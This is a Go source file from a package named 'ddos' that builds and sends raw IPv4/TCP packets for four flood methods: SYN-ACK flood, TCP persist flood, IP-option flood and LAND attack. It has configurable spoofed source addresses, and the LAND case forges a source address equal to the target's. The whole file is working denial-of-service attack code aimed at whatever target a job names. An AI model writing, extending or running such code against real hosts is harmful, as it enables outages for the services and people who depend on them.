package ddos

import (
	"context"
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"net"
	"strings"
	"time"
)

func IsAdvancedRawMethod(id string) bool {
	switch id {
	case "tcp_synack_flood", "tcp_persist_flood", "ip_option_flood", "land_attack":
		return true
	}
	return false
}

func ValidateAdvancedRawRequest(req *JobRequest, method string) error {
	if !IsAdvancedRawMethod(method) {
		return nil
	}
	probe := &job{req: *req}
	if _, err := parseAdvancedRawConfig(probe); err != nil {
		return fmt.Errorf("%w: %v", ErrInvalid, err)
	}
	return nil
}

type advancedRawConfig struct {
	src       net.IP
	ttl       int
	window    int
	mss       int
	payload   int
	optionLen int
	landPort  int
	persistMs int
}

func parseAdvancedRawConfig(j *job) (advancedRawConfig, error) {
	var c advancedRawConfig
	host, portText, err := net.SplitHostPort(j.req.Target)
	if err != nil {
		return c, err
	}
	dst := net.ParseIP(host).To4()
	if dst == nil {
		return c, fmt.Errorf("target host must be IPv4")
	}
	if srcText := strings.TrimSpace(optStr(j, "ipv4", "source", "")); srcText != "" {
		src := net.ParseIP(srcText)
		if src == nil || src.To4() == nil {
			return c, fmt.Errorf("ipv4.source must be IPv4")
		}
		c.src = src.To4()
	}
	c.ttl = optInt(j, "tcp", "ttl", 64)
	switch j.req.Method {
	case "tcp_synack_flood":
		c.window = optInt(j, "tcp", "window", 64240)
		c.mss = optInt(j, "tcp", "mss", 1460)
		if c.window < 1 || c.window > 65535 {
			return c, fmt.Errorf("tcp.window must be in 1..65535")
		}
		if c.mss < 0 || c.mss > 65495 {
			return c, fmt.Errorf("tcp.mss must be in 0..65495")
		}
	case "tcp_persist_flood":
		c.ttl = optInt(j, "tcp", "ttl", 64)
		c.window = optInt(j, "tcp", "window", 0)
		c.payload = optInt(j, "tcp", "payload_size", 1)
		c.persistMs = optInt(j, "tcp", "persist_interval_ms", 0)
		if c.window < 0 || c.window > 65535 {
			return c, fmt.Errorf("tcp.window must be in 0..65535")
		}
		if c.payload < 0 || c.payload > 1400 {
			return c, fmt.Errorf("tcp.payload_size must be in 0..1400")
		}
		if c.persistMs < 0 || c.persistMs > 60000 {
			return c, fmt.Errorf("tcp.persist_interval_ms must be in 0..60000")
		}
	case "ip_option_flood":
		c.ttl = optInt(j, "ipv4", "ttl", 64)
		c.optionLen = optInt(j, "ipv4", "option_length", 40)
		c.payload = optInt(j, "ipv4", "payload_size", 64)
		if c.optionLen < 4 || c.optionLen > 40 || c.optionLen%4 != 0 {
			return c, fmt.Errorf("ipv4.option_length must be a multiple of 4 in 4..40")
		}
		if c.payload < 0 || c.payload > 1400 {
			return c, fmt.Errorf("ipv4.payload_size must be in 0..1400")
		}
	case "land_attack":
		c.ttl = optInt(j, "land", "ttl", 64)
		c.window = optInt(j, "land", "window", 64240)
		c.landPort = optInt(j, "land", "port", 0)
		if c.landPort == 0 {
			fmt.Sscanf(portText, "%d", &c.landPort)
		}
		if c.landPort < 1 || c.landPort > 65535 {
			return c, fmt.Errorf("land.port must be in 1..65535")
		}
		if c.window < 1 || c.window > 65535 {
			return c, fmt.Errorf("land.window must be in 1..65535")
		}
	default:
		return c, fmt.Errorf("unsupported advanced raw method")
	}
	if c.ttl < 1 || c.ttl > 255 {
		return c, fmt.Errorf("ttl must be in 1..255")
	}
	return c, nil
}

func randomUint32() uint32 {
	var b [4]byte
	_, _ = rand.Read(b[:])
	return binary.BigEndian.Uint32(b[:])
}

// buildTCPControlSegment creates a TCP segment with optional MSS option and
// optional payload. Flags/window/sequence values are supplied by the caller.
func buildTCPControlSegment(src, dst net.IP, srcPort, dstPort int, flags byte, seq, ack uint32, window uint16, mss int, payload []byte) ([]byte, error) {
	if src.To4() == nil || dst.To4() == nil || srcPort < 1 || srcPort > 65535 || dstPort < 1 || dstPort > 65535 {
		return nil, fmt.Errorf("invalid TCP segment addresses/ports")
	}
	optLen := 0
	if mss > 0 && flags&0x02 != 0 {
		optLen = 4
	}
	seg := make([]byte, 20+optLen+len(payload))
	binary.BigEndian.PutUint16(seg[0:2], uint16(srcPort))
	binary.BigEndian.PutUint16(seg[2:4], uint16(dstPort))
	binary.BigEndian.PutUint32(seg[4:8], seq)
	binary.BigEndian.PutUint32(seg[8:12], ack)
	seg[12] = byte((20 + optLen) / 4 << 4)
	seg[13] = flags
	binary.BigEndian.PutUint16(seg[14:16], window)
	if optLen == 4 {
		seg[20], seg[21], seg[22], seg[23] = 2, 4, byte(mss>>8), byte(mss)
	}
	copy(seg[20+optLen:], payload)
	binary.BigEndian.PutUint16(seg[16:18], tcpChecksum(src, dst, seg))
	return seg, nil
}

func buildIPv4WithOptions(src, dst net.IP, ttl byte, id uint16, options, upper []byte) ([]byte, error) {
	s4, d4 := src.To4(), dst.To4()
	if s4 == nil || d4 == nil || len(options)%4 != 0 || len(options) > 40 {
		return nil, fmt.Errorf("invalid IPv4 options packet inputs")
	}
	ihl := 20 + len(options)
	total := ihl + len(upper)
	if total > 65535 {
		return nil, fmt.Errorf("IPv4 options packet too large")
	}
	p := make([]byte, total)
	p[0] = byte(0x40 | ihl/4)
	binary.BigEndian.PutUint16(p[2:4], uint16(total))
	binary.BigEndian.PutUint16(p[4:6], id)
	p[8], p[9] = ttl, 17
	copy(p[12:16], s4)
	copy(p[16:20], d4)
	copy(p[20:ihl], options)
	binary.BigEndian.PutUint16(p[10:12], checksum(p[:ihl]))
	copy(p[ihl:], upper)
	return p, nil
}

func advancedRawSource(j *job, c advancedRawConfig, dstPort int) (net.IP, error) {
	if c.src != nil {
		return c.src, nil
	}
	d := net.Dialer{Timeout: 2 * time.Second}
	conn, err := d.Dial("udp4", j.req.Target)
	if err != nil {
		return nil, fmt.Errorf("select IPv4 source: %w", err)
	}
	defer conn.Close()
	ua, ok := conn.LocalAddr().(*net.UDPAddr)
	if !ok || ua.IP.To4() == nil {
		return nil, fmt.Errorf("no IPv4 source selected")
	}
	return ua.IP.To4(), nil
}

func sendAdvancedRawJob(ctx context.Context, j *job) (int, error) {
	c, err := parseAdvancedRawConfig(j)
	if err != nil {
		return 0, err
	}
	host, portText, err := net.SplitHostPort(j.req.Target)
	if err != nil {
		return 0, err
	}
	dst := net.ParseIP(host).To4()
	port := 0
	fmt.Sscanf(portText, "%d", &port)
	if dst == nil || port < 1 || port > 65535 {
		return 0, fmt.Errorf("invalid target")
	}
	src, err := advancedRawSource(j, c, port)
	if err != nil {
		return 0, err
	}
	id := randomIPv4ID()
	var packet []byte
	switch j.req.Method {
	case "tcp_synack_flood":
		seg, e := buildTCPControlSegment(src, dst, randomSourcePort(), port, 0x12, randomUint32(), randomUint32(), uint16(c.window), c.mss, nil)
		if e != nil {
			return 0, e
		}
		packet, err = buildIPv4RawPacket(src, dst, 6, byte(c.ttl), seg, id)
	case "tcp_persist_flood":
		payload := make([]byte, c.payload)
		for i := range payload {
			payload[i] = 'x'
		}
		seg, e := buildTCPControlSegment(src, dst, randomSourcePort(), port, 0x18, randomUint32(), randomUint32(), uint16(c.window), 0, payload)
		if e != nil {
			return 0, e
		}
		packet, err = buildIPv4RawPacket(src, dst, 6, byte(c.ttl), seg, id)
	case "ip_option_flood":
		data := make([]byte, c.payload)
		for i := range data {
			data[i] = 'x'
		}
		full, e := buildIPv4UDPPacket(src, dst, randomSourcePort(), port, data, id)
		if e != nil {
			return 0, e
		}
		opts := make([]byte, c.optionLen)
		for i := range opts {
			opts[i] = 0x01 // NOP; repeated one-byte options are valid IPv4 options
		}
		packet, err = buildIPv4WithOptions(src, dst, byte(c.ttl), id, opts, full[20:])
	case "land_attack":
		seg, e := buildTCPControlSegment(dst, dst, c.landPort, c.landPort, 0x02, randomUint32(), 0, uint16(c.window), 0, nil)
		if e != nil {
			return 0, e
		}
		packet, err = buildIPv4RawPacket(dst, dst, 6, byte(c.ttl), seg, id)
	default:
		return 0, fmt.Errorf("unsupported advanced raw method")
	}
	if err != nil {
		return 0, err
	}
	if err := sendRawIPv4Full(packet, dst); err != nil {
		return 0, err
	}
	if j.req.Method == "tcp_persist_flood" && c.persistMs > 0 {
		t := time.NewTimer(time.Duration(c.persistMs) * time.Millisecond)
		defer t.Stop()
		select {
		case <-ctx.Done():
		case <-t.C:
		}
	}
	return len(packet), nil
}
